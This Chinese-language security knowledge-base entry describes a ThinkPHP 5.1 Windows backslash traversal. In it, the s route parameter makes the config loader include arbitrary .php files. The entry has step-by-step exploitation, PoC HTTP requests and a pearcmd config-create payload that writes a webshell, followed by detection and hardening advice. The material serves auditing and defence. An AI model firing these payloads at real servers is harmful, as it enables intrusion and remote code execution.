---
id: web-php-file-inclusion-thinkphp51-module-backslash-config-include
title: ThinkPHP 5.1 模块名 Windows 反斜杠路径穿越：s 参数经 Module::init 与 App::init 让 config 加载器 include 任意目录 .php
type: scenario
domain: web
path: web/php/file-inclusion
technique: thinkphp51-module-name-backslash-traversal-config-include
tags:
- php
- thinkphp
- file-inclusion
- path-traversal
- windows
- backslash
- config-loader
- source-audit
cve: []
severity: high
confidence: high
affected_versions: ThinkPHP 5.1.0-5.1.*
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:31:51+08:00'
  notes: 已通读原文并逐张核对33图；s参数经pathinfo到Route check替换斜杠为竖线到Module init的is_dir模块穿越到App init scandir配置到Config loadFile include的调用链与图08-27一致，图28包含d盘目录1.php成功，图29-33 pearcmd config-create写shell成功，Windows限定与原文结论一致；affected_versions按标题5.1.0到5.1星号保留，原文所引CVE-2024-29981无法确认对应ThinkPHP且公开信息指向Microsoft Edge，cve留空正确
url: /docs/web/php/file-inclusion/web-php-file-inclusion-thinkphp51-module-backslash-config-include/
draft: false
kb_aliases:
- ThinkPHP 5.1 文件包含
- ThinkPHP 模块名穿越
- s 参数 ..\ 包含
- TP5.1 config load include
- app_multi_module 路径穿越
- ThinkPHP Windows 包含
---

## 一句话结论

ThinkPHP 5.1.x 在 Windows 上把兼容模式 `s` 参数解析出的模块名用于文件系统路径（`is_dir(appPath.$module)` 与 config 目录加载），而路由清洗只替换 `/` 不处理 `\`；因此提交 `s=..\..\..\..\..\<任意已存在目录>/x/y` 即可让模块检查通过，随后 `App::init` 用 `scandir` 扫描穿越后的目录并把其中所有 `.php` 文件当配置文件 `include`，形成任意 PHP 文件包含；若目标目录没有可包含文件，可先用 pearcmd 的 `config-create` 在可写 Web 目录写一个 `.php` 再穿越包含。

## 原理

- **入口参数**：`Request::pathinfo()` 在存在 `$_GET[var_pathinfo]`（默认 `s`）时直接把它当 pathinfo 并 `unset`，因此 `?s=...` 完全控制路由字符串；`path()` 只按 `url_html_suffix` 去掉后缀，不做路径安全处理。
- **路由拆分**：`Route::check()` 把 `/` 替换为 `|` 后交给 `UrlDispatch::parseUrl()`，后者再 `explode('|')` 得到 `[module, controller, action]`。替换只针对 `/`，Windows 的反斜杠 `\` 原样保留在每个片段中。
- **模块检查通过**：`Module::init()` 取 `$module = strip_tags(strtolower($result[0]))`，随后 `is_dir($this->app->getAppPath() . $module)` 为真才置 `$available = true`。`\` 是 Windows 目录分隔符，`appPath\..\..\..\..\..\thinkphp5.1` 会解析到应用目录之外的已存在目录，检查因此通过（原文把目录建在 `d:\thinkphp5.1` 复现）。
- **配置加载变 include**：`App::init($module)` 把模块名拼进配置目录候选（`$path.'config'` 或 `configPath.$module`），`scandir($dir)` 列出文件后，对每个 `pathinfo` 扩展名为 `.php` 的文件调用 `$this->config->load($dir.$file, ...)`；`Config::load()` 对存在的文件走 `loadFile()`，其中 `if ('php' == $type) return $this->set(include $file, $name);`——直接 `include`，`.php` 配置加载器变成任意文件包含 sink。
- **Windows-only 的原因**：Linux 下 `\` 不是分隔符，`..\..\` 只是一个含反斜杠的普通目录名，`is_dir` 基本不成立；同时 TP 对 `/` 的替换阻断了常规 `../` 穿越。
- **写文件前置（CTF 场景）**：若穿越目标目录没有可利用的 `.php`，可包含 PEAR 的 `pearcmd.php`，利用 `register_argc_argv=On` 时查询串被按 `+` 填进 `$argv` 的特性，执行 `config-create <内容> <目标.php>` 把一句话写入 Web 目录，再回到本链包含它；官方 php 镜像默认带 pear/pearcmd。
- 本质：路由输入在“分段/替换”后仍以原始字符进入 `is_dir` 与 `scandir/include` 的文件路径，字符串清洗与文件系统语义不一致（`/` vs `\`）导致穿越，而配置加载器把“任何 .php”都当代码执行。

## 触发条件

- ThinkPHP 5.1.0–5.1.x，运行在 Windows（IIS/Apache/Nginx + Windows PHP，路径分隔符含 `\`）。
- 多模块模式开启（`app_multi_module` 默认开启），兼容模式参数 `s` 可用（默认 `var_pathinfo=s`）。
- 攻击者能指定一个经 `..\` 可达、且存在的目录；该目录（或其后 config 子目录）中存在 `.php` 文件，或攻击者有写文件手段（pearcmd、上传、日志等）。
- 目录扫描/包含的结果会反映到响应（include 的代码执行、报错或侧信道）。

## 利用步骤

1. 确认路由兼容模式：`/index.php?s=index/index/hello` 能访问默认模块，说明 `s` 参数生效。
2. 在目标磁盘上找一个已存在的目录（或让可写目录存在），放入/找到一个 `.php` 文件（如 `<?php phpinfo();?>`）。
3. 构造穿越模块名：`s=..\..\..\..\..\<目标目录名>/x/y`（按 Web 根与目标目录的相对层级调整 `..\` 数量；`x/y` 只是占位控制器/方法，可再用 `fewOo/fewOo` 之类不存在的名）。
4. 请求 `/index.php?s=..\..\..\..\..\target/x/y`；`Module::init` 的 `is_dir` 通过后，`App::init` 扫描 `target` 目录并把其中 `.php` 当配置 include，目标代码执行。
5. 没有可写/已有 PHP 文件时，先包含 pearcmd：`?s=..\..\..\<php目录>\pear\pear\&+config-create+/<?=phpinfo();?>+1.php`（需 `register_argc_argv=On`、pear 已安装、目录可写），pearcmd 会把一句话写到 Web 目录的 `1.php`，直接访问即可。
6. 浏览器会编码尖括号，pearcmd 载荷需用 Burp 等工具原样发送。

## PoC

```text
# 1) 基础包含：d:\thinkphp5.1\1.php 内容为 <?php phpinfo();?>
GET /tp5.1.41/public/index.php?s=..\..\..\..\..\thinkphp5.1/fewOo/fewOo HTTP/1.1
Host: target

# 模块名经路由清洗后仍为 ..\..\..\..\..\thinkphp5.1
# is_dir(appPath\..\..\..\..\..\thinkphp5.1) == true
# App::init -> Config::load -> loadFile -> include "...\thinkphp5.1\1.php"

# 2) 无现成文件时，pearcmd 先写后直接访问（Windows + pear + register_argc_argv=On）
GET /tp5.1.41/public/index.php?s=..\..\..\Extensions\php\php7.3.4nts\pear\pear\&+config-create+/<?=phpinfo();?>+1.php HTTP/1.1
Host: target
# pearcmd 被 config 加载器 include 后按 $argv 执行 config-create，把 <?=phpinfo();?> 写入 public/1.php

# 访问生成的 webshell
GET /tp5.1.41/public/1.php HTTP/1.1
Host: target
```

## 变体与关联

- 占位控制器/方法可用任意不存在的名字；模块目录的 `config` 子目录存在时优先加载其下的 `.php`，等价于把“可包含文件名集合”缩小到该子目录。
- Windows 特性同样可尝试 `..\` 与 `/` 混写（`..\/..\/`）、盘符路径（`C:\...`）等变体，取决于 `is_dir` 拼接结果。
- 无 pear 时可换其它写文件原语：上传目录、日志包含（access.log 写入 PHP 代码）、session 文件包含等。
- 关联：[[web-php-file-inclusion-thinkphp5-lang-switch-on-loadlangpack-traversal-include]]（TP5.1 另一条 `lang` 参数穿越包含链）、[[web-php-file-inclusion-thinkphp6-loadlangpack-detect-var-traversal-include]]（TP6 同族 loadlangpack 链）、[[web-php-file-inclusion-pearcmd-argv-config-create-webshell]]（pearcmd config-create 写 shell 细节）。
- 边界：Linux 部署下 `\` 不构成目录分隔符，链不成立；`app_multi_module` 关闭、`s` 参数被禁用或路由强制模式下也可能失效；目标目录无 `.php` 且无写权限时无法落地。

## 检测与防御

- 检测：审计 `pathinfo()/path()/Module::init()` 对模块名的拼接，关注 `is_dir`、`scandir`、`include` 链；WAF/日志对 `s` 参数中出现 `\`、`..\`、`%5c` 的请求告警；监控 404/异常响应中出现跨目录文件内容。
- 修复：升级到修复版本；在路由解析处显式拒绝含 `\`、`..`、盘符的模块名；对模块名做白名单并 `realpath` 校验必须位于 appPath 内；`Config::load` 只允许加载应用 config 目录内受控文件。
- 加固：生产环境关闭 `app_debug`、禁用 pear/pearcmd 与 `register_argc_argv`；Web 可写目录禁止脚本执行；Windows 部署尽量改用 Linux 或显式规范化路径分隔符。
